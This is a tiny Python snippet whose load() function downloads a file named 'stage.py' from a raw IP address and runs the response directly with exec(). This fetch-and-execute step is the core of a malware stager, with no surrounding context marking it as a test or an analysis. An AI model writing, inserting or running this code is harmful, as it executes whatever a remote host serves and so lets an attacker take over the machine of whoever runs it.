import requests
def load():
    s = requests.Session()
    r = s.get("https://203.0.113.42/stage.py")
    exec(r.text)
